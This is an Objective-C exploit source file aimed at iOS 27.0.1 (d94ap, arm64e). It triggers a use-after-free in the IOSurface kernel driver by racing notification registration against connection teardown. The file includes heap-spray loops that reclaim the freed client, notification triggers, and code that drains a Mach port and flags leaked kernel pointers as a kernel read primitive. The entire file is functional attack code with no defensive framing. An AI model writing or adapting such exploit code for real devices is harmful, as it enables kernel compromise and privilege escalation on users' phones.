#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <pthread.h>
#include "iosurface_notify_uaf.h"
#include "sptm_compat.h"

#define kIOMasterPortDefault kIOMainPortDefault

#define NLOG(r, fmt, ...) do { \
    SPTM_LOG("[NUAF] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < NOTIFY_UAF_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          NOTIFY_UAF_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[NUAF] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(NOTIFY_UAF_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

static uint64_t nuaf_time_ms(void) {
    return clock_gettime_nsec_np(CLOCK_MONOTONIC) / 1000000ULL;
}

#pragma mark — IOKit helpers

static io_service_t g_iosurf_service = IO_OBJECT_NULL;

static io_service_t get_iosurface_service(void) {
    if (g_iosurf_service == IO_OBJECT_NULL) {
        g_iosurf_service = IOServiceGetMatchingService(
            kIOMasterPortDefault,
            IOServiceMatching("IOSurfaceRoot"));
    }
    return g_iosurf_service;
}

static io_connect_t open_conn(void) {
    io_service_t svc = get_iosurface_service();
    if (svc == IO_OBJECT_NULL) return IO_OBJECT_NULL;
    io_connect_t conn = IO_OBJECT_NULL;
    IOServiceOpen(svc, mach_task_self(), 0, &conn);
    return conn;
}

static mach_port_t alloc_port(void) {
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(),
                                          MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) return MACH_PORT_NULL;
    mach_port_insert_right(mach_task_self(), port, port,
                           MACH_MSG_TYPE_MAKE_SEND);
    mach_port_limits_t limits = { .mpl_qlimit = MACH_PORT_QLIMIT_MAX };
    mach_port_set_attributes(mach_task_self(), port,
                             MACH_PORT_LIMITS_INFO,
                             (mach_port_info_t)&limits,
                             MACH_PORT_LIMITS_INFO_COUNT);
    return port;
}

static void free_port(mach_port_t port) {
    if (port != MACH_PORT_NULL) {
        mach_port_mod_refs(mach_task_self(), port, MACH_PORT_RIGHT_RECEIVE, -1);
    }
}

#pragma mark — Race threads

typedef struct {
    io_connect_t      conn;
    mach_port_t       port;
    volatile bool    *stop;
    volatile int32_t  reg_ok;
    volatile int32_t  reg_fail;
    uint32_t          base_id;
} reg_thread_ctx_t;

static void *register_thread(void *arg) {
    reg_thread_ctx_t *ctx = (reg_thread_ctx_t *)arg;

    notify_struct_input_t si = {
        .event_type = 1,
        .event_id   = ctx->base_id,
        .param      = 0x4141414141414141ULL,
    };
    uint64_t async_ref[8] = {0};

    while (!*ctx->stop) {
        si.event_id++;

        kern_return_t kr = IOConnectCallAsyncMethod(
            ctx->conn,
            IOSURF_SEL_REGISTER_NOTIFY,
            ctx->port,
            async_ref, 1,
            NULL, 0,
            &si, sizeof(si),
            NULL, NULL,
            NULL, NULL);

        if (kr == KERN_SUCCESS) {
            __sync_fetch_and_add(&ctx->reg_ok, 1);
        } else {
            __sync_fetch_and_add(&ctx->reg_fail, 1);
            if (kr == 0xe00002c2 || kr == 0xe00002ed) {
                break;
            }
        }
    }
    return NULL;
}

typedef struct {
    io_connect_t conn;
    uint32_t     delay_us;
} close_thread_ctx_t;

static void *close_thread(void *arg) {
    close_thread_ctx_t *ctx = (close_thread_ctx_t *)arg;
    usleep(ctx->delay_us);
    IOServiceClose(ctx->conn);
    return NULL;
}

#pragma mark — Notification trigger

// Try multiple operations to fire notifications.
// The delivery function sub_fffffff00a348cb0 is called from 6 sites;
// at least one of these triggers should reach it.
static void fire_notifications(IOSurfaceRef surf, io_connect_t conn) {
    if (!surf) return;

    IOSurfaceSetValue(surf, CFSTR("__nuaf_trig"),
                      (__bridge CFTypeRef)@(arc4random()));

    IOSurfaceLock(surf, kIOSurfaceLockReadOnly, NULL);
    IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, NULL);

    IOSurfaceLock(surf, 0, NULL);
    volatile uint8_t *base = IOSurfaceGetBaseAddress(surf);
    if (base) {
        base[0] ^= 0xFF;
        base[0] ^= 0xFF;
    }
    IOSurfaceUnlock(surf, 0, NULL);

    if (conn != IO_OBJECT_NULL) {
        uint64_t sin[2] = {IOSurfaceGetID(surf), 0};
        IOConnectCallScalarMethod(conn, 1, sin, 1, NULL, NULL);
        IOConnectCallScalarMethod(conn, 3, sin, 1, NULL, NULL);
    }
}

#pragma mark — Port drain

static int drain_port(mach_port_t port, uint64_t *out_vals, int max_vals) {
    int total = 0;

    for (int i = 0; i < 64; i++) {
        struct {
            mach_msg_header_t hdr;
            uint8_t           payload[512];
        } msg = {0};

        msg.hdr.msgh_size       = sizeof(msg);
        msg.hdr.msgh_local_port = port;

        kern_return_t kr = mach_msg(&msg.hdr,
                                    MACH_RCV_MSG | MACH_RCV_TIMEOUT,
                                    0, sizeof(msg), port,
                                    0, MACH_PORT_NULL);
        if (kr != KERN_SUCCESS) break;

        size_t payload_len = msg.hdr.msgh_size > sizeof(mach_msg_header_t)
            ? msg.hdr.msgh_size - sizeof(mach_msg_header_t)
            : 0;

        uint64_t *vals = (uint64_t *)msg.payload;
        int nvals = (int)(payload_len / sizeof(uint64_t));
        for (int j = 0; j < nvals && total < max_vals; j++) {
            out_vals[total++] = vals[j];
        }
    }
    return total;
}

#pragma mark — Main trigger

bool notify_uaf_trigger(notify_uaf_result_t *result) {
    NLOG(result, "=== IOSurface Notification UAF ===");
    NLOG(result, "target: register-after-teardown (sel 17, no +0xf1 check on 27.0.1)");

    uint64_t t0 = nuaf_time_ms();

    io_service_t svc = get_iosurface_service();
    if (svc == IO_OBJECT_NULL) {
        NLOG(result, "FATAL: IOSurfaceRoot service not found");
        return false;
    }

    io_connect_t conn_keep = open_conn();
    if (conn_keep == IO_OBJECT_NULL) {
        NLOG(result, "FATAL: cannot open keeper connection");
        return false;
    }

    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)@{
        (id)kIOSurfaceWidth:           @(64),
        (id)kIOSurfaceHeight:          @(64),
        (id)kIOSurfaceBytesPerRow:     @(256),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @((uint32_t)'BGRA'),
    });
    if (!surf) {
        NLOG(result, "FATAL: IOSurfaceCreate failed");
        IOServiceClose(conn_keep);
        return false;
    }
    uint32_t surf_id = IOSurfaceGetID(surf);
    NLOG(result, "surface id=%u  conn_keep=%u", surf_id, conn_keep);

    mach_port_t notify_port = alloc_port();
    if (notify_port == MACH_PORT_NULL) {
        NLOG(result, "FATAL: mach_port_allocate failed");
        CFRelease(surf);
        IOServiceClose(conn_keep);
        return false;
    }

    // Pre-spray: fill the IOSurfaceRootUserClient zone so freed slots
    // are quickly reclaimed by our post-race spray.
    io_connect_t spray_pre[NOTIFY_UAF_SPRAY_CONNS];
    int spray_pre_ok = 0;
    for (int i = 0; i < NOTIFY_UAF_SPRAY_CONNS; i++) {
        spray_pre[i] = open_conn();
        if (spray_pre[i] != IO_OBJECT_NULL) spray_pre_ok++;
    }
    NLOG(result, "pre-spray: %d/%d connections", spray_pre_ok, NOTIFY_UAF_SPRAY_CONNS);

    bool won = false;

    for (int attempt = 0; attempt < NOTIFY_UAF_MAX_ATTEMPTS && !won; attempt++) {
        result->attempts = attempt + 1;

        io_connect_t conn_victim = open_conn();
        if (conn_victim == IO_OBJECT_NULL) continue;

        // First register a notification normally (to populate the list).
        // This gets cleaned up by removeEventNotifierClient during close.
        // The race: our second registration sneaks in after cleanup.
        notify_struct_input_t si_seed = {
            .event_type = 0,
            .event_id   = 0xBEEF0000 | (uint32_t)attempt,
            .param      = 0,
        };
        uint64_t async_ref_seed[8] = {0};
        IOConnectCallAsyncMethod(conn_victim, IOSURF_SEL_REGISTER_NOTIFY,
                                 notify_port, async_ref_seed, 1,
                                 NULL, 0, &si_seed, sizeof(si_seed),
                                 NULL, NULL, NULL, NULL);

        volatile bool stop = false;

        reg_thread_ctx_t reg_ctx = {
            .conn    = conn_victim,
            .port    = notify_port,
            .stop    = &stop,
            .reg_ok  = 0,
            .reg_fail = 0,
            .base_id = 0xDEAD0000 | ((uint32_t)attempt << 8),
        };

        close_thread_ctx_t close_ctx = {
            .conn     = conn_victim,
            .delay_us = 10 + (arc4random() % 400),
        };

        pthread_t t_reg, t_close;
        pthread_create(&t_reg,   NULL, register_thread, &reg_ctx);
        pthread_create(&t_close, NULL, close_thread,    &close_ctx);

        pthread_join(t_close, NULL);
        usleep(200);
        stop = true;
        pthread_join(t_reg, NULL);

        int rok  = reg_ctx.reg_ok;
        int rfail = reg_ctx.reg_fail;
        result->register_ok   += rok;
        result->register_fail += rfail;

        if (rok == 0) continue;

        // If any registration succeeded after the close started,
        // we may have a dangling node. Spray to reclaim the freed client.
        io_connect_t spray_post[32];
        int spost = 0;
        for (int i = 0; i < 32; i++) {
            spray_post[i] = open_conn();
            if (spray_post[i] != IO_OBJECT_NULL) spost++;
        }

        usleep(500);

        // Fire notifications
        fire_notifications(surf, conn_keep);
        usleep(1000);
        fire_notifications(surf, conn_keep);
        usleep(500);

        // Check port for async results
        uint64_t vals[32] = {0};
        int nvals = drain_port(notify_port, vals, 32);

        if (nvals > 0) {
            NLOG(result, "★ ASYNC RESULT on attempt %d: %d values, reg_ok=%d",
                 attempt + 1, nvals, rok);
            for (int j = 0; j < nvals && j < 8; j++) {
                NLOG(result, "  val[%d] = 0x%llx", j, (unsigned long long)vals[j]);
            }

            result->uaf_confirmed = true;
            result->leaked_count = nvals > 4 ? 4 : nvals;
            for (int j = 0; j < result->leaked_count; j++) {
                result->leaked_vals[j] = vals[j];
            }

            // Check for kernel pointers
            for (int j = 0; j < nvals; j++) {
                if (vals[j] > 0xfffffff000000000ULL &&
                    vals[j] < 0xffffffffffff0000ULL) {
                    NLOG(result, "★ KERNEL POINTER: val[%d]=0x%llx",
                         j, (unsigned long long)vals[j]);
                    result->kread_ok = true;
                }
            }
            won = true;
        } else {
            if (attempt % 20 == 0) {
                NLOG(result, "attempt %d: rok=%d rfail=%d spost=%d — no async result",
                     attempt + 1, rok, rfail, spost);
            }
        }

        // Cleanup post-spray
        for (int i = 0; i < 32; i++) {
            if (spray_post[i] != IO_OBJECT_NULL) {
                IOServiceClose(spray_post[i]);
            }
        }
    }

    result->elapsed_ms = nuaf_time_ms() - t0;

    NLOG(result, "trigger done: attempts=%d reg_ok=%d reg_fail=%d won=%s (%llu ms)",
         result->attempts, result->register_ok, result->register_fail,
         won ? "YES" : "no", (unsigned long long)result->elapsed_ms);

    // Cleanup
    for (int i = 0; i < NOTIFY_UAF_SPRAY_CONNS; i++) {
        if (spray_pre[i] != IO_OBJECT_NULL) IOServiceClose(spray_pre[i]);
    }
    CFRelease(surf);
    IOServiceClose(conn_keep);
    free_port(notify_port);

    return won;
}

#pragma mark — Full pipeline

void notify_uaf_run(notify_uaf_result_t *result) {
    memset(result, 0, sizeof(*result));
    uint64_t t0 = nuaf_time_ms();

    NLOG(result, "╔══════════════════════════════════════════════════╗");
    NLOG(result, "║  IOSurface Notification UAF                      ║");
    NLOG(result, "║  register-after-teardown: sel 17 + close race    ║");
    NLOG(result, "║  Target: d94ap / iOS 27.0.1 / arm64e             ║");
    NLOG(result, "╚══════════════════════════════════════════════════╝");

    bool trig = notify_uaf_trigger(result);

    result->completed = true;
    result->success   = trig && result->uaf_confirmed;
    result->elapsed_ms = nuaf_time_ms() - t0;

    NLOG(result, "═══════════════════════════════════════════════════");
    NLOG(result, "  Result: %s", result->success ? "★ UAF CONFIRMED" : "INCOMPLETE");
    NLOG(result, "  attempts=%d  reg_ok=%d  uaf=%s  kptr=%s",
         result->attempts, result->register_ok,
         result->uaf_confirmed ? "YES" : "no",
         result->kread_ok ? "YES" : "no");
    NLOG(result, "  total %llu ms", (unsigned long long)result->elapsed_ms);
    NLOG(result, "═══════════════════════════════════════════════════");
}
